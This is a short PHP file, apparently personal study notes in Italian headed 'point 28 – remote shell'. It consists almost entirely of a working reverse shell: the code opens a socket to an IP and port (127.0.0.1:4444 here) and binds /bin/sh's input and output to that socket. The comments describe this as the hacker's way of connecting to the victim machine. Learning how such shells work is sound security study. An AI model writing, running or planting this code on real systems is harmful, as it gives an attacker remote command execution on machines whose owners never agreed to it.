<?php

// APPUNTI PUNTO 28 - SHELL DA REMOTO///////////////////////////////////////////////////////////////////////////////////////////////

// Devo lanciare questo comando (serve a l'hacker per connettersi alla macchina vittima):
// Lanciando questa riga di comando metto in contatto la macchina vittima con la macchina dell'hacker

$ip = '127.0.0.1'; // Si connette a questo indirizzo IP

$port = 4444; // Si connette a questa porta


$sock = fsockopen($ip, $port);
if ($sock) {
    fwrite($sock, "Connection failed\n");
    $proc = proc_open('/bin/sh', array(0 =>$sock, 1 => $sock, 2 => $sock), $pipes);
}


// FINE APPUNTI PUNTO 28 - SHELL DA REMOTO//////////////////////////////////////////////////////////////////////////////////////////////////

?>